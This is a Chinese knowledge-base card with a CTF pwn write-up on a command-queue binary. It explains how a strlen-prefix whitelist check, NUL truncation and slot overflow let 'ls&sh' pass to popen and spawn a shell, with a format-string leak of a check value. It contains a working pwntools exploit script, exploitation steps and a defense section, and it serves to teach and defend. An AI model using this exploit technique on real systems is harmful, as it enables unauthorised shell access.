---
id: ctf-pwn-command-queue-strlen-prefix-nul-slot-overflow-sh
title: 命令队列前缀校验 + NUL 截断绕过：比较只取 strlen(期望命令) 字节，槽位被溢写成 ls&sh 后 popen 执行拿 shell
type: scenario
domain: ctf
path: ctf/pwn
technique: command-queue-strlen-prefix-check-null-slot-overflow
tags:
- ctf
- pwn
- command-injection
- whitelist-bypass
- null-byte
- format-string
- popen
- stack-overflow
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1153
  verified_at: '2026-12-13T12:13:39+08:00'
  notes: 已对照原文与8张图片核对：input_times<=1||>7 加密分支、%8$s 泄露堆上随机数并 recv(10) 到 NUL 前、read(0x20)+槽位整体后移+按读入长度逐字节拷贝、sub_1637 按 strlen(a1 偏移) 前缀比较且 strlen(slot)<=5、ls 前缀通过后 popen 执行 ls&sh 得 shell，均与图01-08一致；卡内无比赛名、无实际 flag、无 source 字段；affected_versions 未填（二进制题无版本信息）；dedup rec=new，两条关联卡链接存在且非同链。
url: /docs/ctf/pwn/ctf-pwn-command-queue-strlen-prefix-nul-slot-overflow-sh/
draft: false
kb_aliases:
- 命令队列 strlen 前缀校验绕过
- ls\0 通过校验 ls&sh 执行
- 队列槽位溢出 ls&sh
- 命令白名单 NUL 截断
- popen 命令注入 getShell
---

## 一句话结论

一个带“命令队列”的 Linux 交互程序先用 `strcmp` 把当前命令与队列槽位比对，但比较长度取自**期望命令的 `strlen`**：期望输入 `ls\0` 时只比较前 2 字节，而队列槽位已被上一轮输入溢出覆盖成 `ls&sh\0`，前 2 字节相同即通过校验；随后 `command_list` 保存并在执行时 `popen` 的是槽位里的完整字符串 `ls&sh`，shell 将其解释为 `ls & sh`，从而在 `ls` 之后拉起一个 shell，getshell。

## 原理

- **加密分支的绕过**：程序在主循环里仅当 `input_times <= 1 || input_times > 7` 时对输入做固定加密并改写，先发送两次 `ls` 把 `input_times` 推过 2（`ls` 是白名单命令），后续命令就不再进入加密分支，payload 得以保持原样。
- **格式化字符串泄露随机数**：输入被 `sprintf(src, s)` / `strcat(dest, src)` / `puts(dest)` 处理，直接作为格式化串；用 `%8$s` 可泄露堆上作为校验用的随机值。该随机值在堆上不足 8 字节且后面是 `\x00`，`strcmp` 遇到 NUL 截止，因此要用 `p.recv(10)` 接收 `\x00` 前的全部字节，才能拿到完整随机数并通过下一关。
- **队列校验的缺陷**：队列输入 `read(0, buf, 0x20)` 后要求前 6 字节为 `queue\0`；随后代码把已有命令槽整体后移一层，并按 `v5`（读入长度）逐字节 `s1[k] = buf[k]` 写入命令数组——长度来自输入而不是固定槽宽，槽位可被溢出/嵌入 NUL 改写。校验函数 `sub_1637` 对每个槽位先检查 `strlen(slot) <= 5`，再循环
  ```c
  for (j = 0; j < strlen((char *)(6*(i - v4) + a1)); ++j)
      if (a1[6*(i - v4) + j] != s1[6*i + j]) my_err1();
  ```
  比较长度是**期望命令串 `a1`（即当前输入如 `ls\0`）的 strlen**，不是槽位本身的长度，且不检查槽位剩余字节。
- **NUL 截断 + 前缀匹配**：发送 `ls\x00` 作为期望命令，`strlen("ls")=2`，只比较槽位前 2 字节；而槽位实际内容被队列 payload 布置成 `ls&sh\0`（前 2 字节 `ls` 相同），于是校验通过。校验后命令队列保存的是完整槽位字符串 `ls&sh`。
- **执行到 shell**：后续执行队列时 `popen(s, "r")` 把 `ls&sh` 交给 shell；`&` 是命令分隔符，`ls & sh` 先后台执行 `ls` 再启动 `sh`，与交互端连接后即得到 shell。
- **本质**：校验用的“期望值”与真正被保存/执行的“槽位值”不是同一个对象，且比较长度由攻击者可控的前缀长度决定；NUL 截断让两者在 `strlen` 视角下相同，而执行时 shell 读到完整槽位。

## 触发条件

- Linux 交互程序存在命令队列/白名单机制，校验按 `strlen(期望命令)` 做前缀比较，未校验槽位长度与剩余字节。
- 队列写入按读入长度逐字节拷贝且可从输入中嵌入 NUL 构造多段槽位，槽位可被溢出/覆盖。
- 程序在通过校验后用 `popen/system` 执行保存的槽位字符串。
- 能绕过前置加密（如通过白名单命令累计 `input_times` 跳过加密）并完成随机数泄露关卡。

## 利用步骤

1. 逆向主循环：确认 `input_times` 的加密条件（`<=1 || >7`），先发送两次白名单命令 `ls` 使计数进入 2~7 区间，跳过加密。
2. 触发格式化字符串：发送 `%8$s`，用 `p.recv(10)` 接收堆上随机值到 NUL 前的所有字节，作为校验值回送。
3. 构造队列 payload：在 32 字节读入内用 NUL 切分槽位，使被验证的当前命令槽为 `ls&sh\0`，同时让校验器按预期序列（如 `queue`、`clear`、`exit`）逐槽检查；关键点是期望命令只写 `ls\0` 前缀，让 `strlen` 截断比较通过。
4. 发送队列 payload（如 `queue\0clear\0exit\0\0ls&sh`）覆盖命令数组；校验器对 `ls\0` 只比 2 字节，`ls&sh` 前 2 字节匹配，校验通过，槽位被加入 commandlist。
5. 再发送 `ls&sh` 触发执行，`popen("ls&sh")` 由 shell 解释为 `ls & sh`，得到交互 shell；读取 flag。

## PoC

文章完整 exp 的关键段（地址/目标需按实际环境替换）：

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
p = remote('target', 9999)

p.recvuntil("\nCommands: ")
p.sendline('ls'); p.recvuntil('Executing: ')      # 第 1 次，input_times 增加
p.sendline('ls'); p.recvuntil('Executing: ')      # 第 2 次，跳过加密分支
p.sendline('%8$s'); p.recvuntil('Executing: ')    # 格式化字符串泄露随机数
num = p.recv(10)                                   # 堆上 \x00 前全部字节
p.sendline(num)                                    # 回送随机数过校验

p.sendline('queue\00clear\x00exit\x00\00ls&sh')    # 队列槽位溢出：ls&sh
p.sendline('ls&sh')                                # 触发 popen -> shell
p.interactive()
```

执行后即可在 shell 中 `cat flag.txt`。

## 变体与关联

- 同属“校验对象与执行对象不一致”的命令注入，但机制不同：只校验首 token + `shell=True` 见 [[ctf-pwn-encrypted-command-whitelist-bypass-shell-injection]]；黑名单提前退出导致未终止串拼接见 [[ctf-pwn-filter-early-exit-no-null-heap-residual-semicolon-sh]]。本条是“比较长度用 strlen(期望前缀) + NUL 截断 + 槽位溢出”。
- 若程序不允许嵌入 NUL，可尝试用换行/分号在槽位尾部注入；若槽位长度固定且禁止溢出，可寻找队列指针/长度字段的整数问题。
- 格式化字符串泄露随机数属于通用前置：任何把用户输入直接 `sprintf/printf` 的程序都可用 `%N$s` 读取栈/堆上的校验值。

## 检测与防御

- 校验必须针对“将被执行的完整字符串”，并同时校验长度、字符集（拒绝 `&`、`;`、`|`、反引号、换行、NUL）与槽位边界；不要用 `strlen(期望值)` 决定比较长度。
- 命令队列写入按固定槽宽截断并显式写 NUL，禁止按输入长度越界拷贝；所有长度字段做边界检查。
- 不要把用户输入直接作为格式化串（`printf(user_input)`），使用 `printf("%s", user_input)`。
- 执行命令时避免 `system/popen` 拼接，使用 `execve` 参数数组或严格白名单；对命令分隔符做词法级解析而非字符串比较。
